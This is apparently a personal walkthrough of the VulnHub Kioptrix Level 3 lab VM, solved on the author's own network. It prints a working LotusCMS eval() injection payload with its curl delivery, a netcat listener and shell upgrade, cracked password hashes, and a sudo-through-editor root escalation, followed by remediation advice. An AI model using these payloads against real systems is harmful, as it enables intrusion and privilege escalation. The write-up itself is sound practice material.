# Kioptrix Level 3

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-10 |
| **Techniques** | Enumeration, Command Injection, Reverse Shell, Brute Force, Credential Reuse, Privilege Escalation |
| **Tools** | nmap, gobuster, curl, phpMyAdmin, [CrackStation](https://crackstation.net/), netcat, ht |

## Summary

*Kioptrix Level 3 (VulnHub, hostname Kioptrix3) is a beginner Linux box on an old Ubuntu 8.04 stack. The chain: enumerate the web app (Apache 2.2.8, PHP 5.2.4) and spot that it runs LotusCMS 3.0, which has an eval()-based remote code execution bug; hand-craft the injection to run commands as www-data, upgrade to a reverse shell, then loot the Gallarific gallery config for MySQL credentials. An exposed phpMyAdmin opens the gallery database, whose dev\_accounts table holds MD5 password hashes — cracked offline on [CrackStation](https://crackstation.net/). SSH refused the box's legacy key-exchange, so I su'd to loneferret inside the shell and escalated: loneferret may run the ht editor as root via sudo, so I edited /etc/sudoers and dropped to a root shell.*

## Target & scope

- **Platform / source:** VulnHub — Kioptrix Level 3 (VirtualBox VM; hostname Kioptrix3; site vhost kioptrix3.com)
- **Target:** 192.168.56.105 (host-only network)
- **Attacker:** 192.168.56.1
- **Exposed services:** SSH 22, HTTP 80
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

### Port & service scan

```bash
sudo nmap -sS -sV -p- 192.168.56.105
```

| Port | Service | Version |
| --- | --- | --- |
| 22/tcp | ssh | OpenSSH 4.7p1 Debian (protocol 2.0) |
| 80/tcp | http | Apache httpd 2.2.8 (Ubuntu) PHP/5.2.4 with Suhosin-Patch |

Browsing shows the site runs **LotusCMS 3.0**.

### Directory enumeration

```bash
gobuster dir -u http://192.168.56.105 -w /usr/share/wordlists/SecLists-master/Discovery/Web-Content/common.txt
```

Notable hits: `/gallery`, `/phpmyadmin`, `/cache`, `/core`, `/modules`, `/style`, `index.php`.

## Findings

1. **LotusCMS 3.0 — eval() remote code execution** ([Exploit-DB 18565](https://www.exploit-db.com/exploits/18565)). The CMS passes the `page` parameter into a PHP `eval()`.
2. **Hardcoded MySQL credentials** in the Gallarific gallery config: `root` / `fuckeyou`.
3. **Exposed phpMyAdmin** — reachable from the network.
4. **Weak password storage** — unsalted MD5 hashes that crack instantly.
5. **Password reuse** — gallery account password is also the Linux user's password.
6. **sudo misconfiguration** — loneferret may run the `ht` editor as root.

## Exploitation

### 1. LotusCMS eval() RCE → command execution

```txt
page=index');${system('id')};#
```

Delivered with printf piped into curl:

```bash
printf '%s' 'page=index'"'"');${system('"'"'id'"'"')};#' | curl -X POST http://192.168.56.105/index.php --data-binary @-
```

Response: `uid=33(www-data) gid=33(www-data) groups=33(www-data)` — confirmed.

### 2. Reverse shell + TTY upgrade

```bash
nc -lvnp 4444      # listener
python -c 'import pty;pty.spawn("/bin/bash")'   # TTY upgrade
```

### 3. Loot the gallery config

```php
// /home/www/kioptrix3.com/gallery/gconfig.php
$GLOBALS["gallarific_mysql_password"] = "fuckeyou";
```

### 4. phpMyAdmin → crack the dev\_accounts hashes

| Username | MD5 hash | Cracked ([CrackStation](https://crackstation.net/)) |
| --- | --- | --- |
| dreg | 0d3eccfb887aabd50f243b3f155c0f85 | Mast3r |
| loneferret | 5badcaf789d3d1d09794d8f021f40f0e | starwars |

### 5. Foothold as loneferret

```bash
su loneferret      # password: starwars
```

## Privilege escalation — sudo + the ht editor

```bash
sudo -l
# (root) NOPASSWD: /usr/local/bin/ht
```

```bash
export TERM=xterm
sudo /usr/local/bin/ht     # open /etc/sudoers, give loneferret full sudo
sudo /bin/bash
id
# uid=0(root) gid=0(root)
```

## Proof / flags

```bash
cat /root/Congrats.txt
```

## Remediation

- **LotusCMS eval() RCE — Critical.** Never pass request data into `eval()`.
- **Hardcoded DB credentials — High.** Use strong, unique credentials.
- **Exposed phpMyAdmin — High.** Bind to localhost or put behind authentication.
- **Weak password hashing — High.** Use bcrypt/argon2.
- **sudo misconfiguration — Critical.** Never allow editors through sudo.

## Lessons & what I looked up

- **Reliance this box:** Hint used.
- **Biggest learnings:** (1) PHP `eval()` on user input is instant RCE; (2) `--data-binary @-` pipes a byte-exact body from stdin; (3) any editor runnable as root via sudo is a direct path to editing `/etc/sudoers`; (4) `export TERM=xterm` revives curses apps in a bare shell.

> This is my first **eval() / PHP code-injection** RCE.

---

Related: Concept: Shells (Bind, Reverse & Listeners) · Playbook: Network Service Exploitation (Foothold → Privesc)
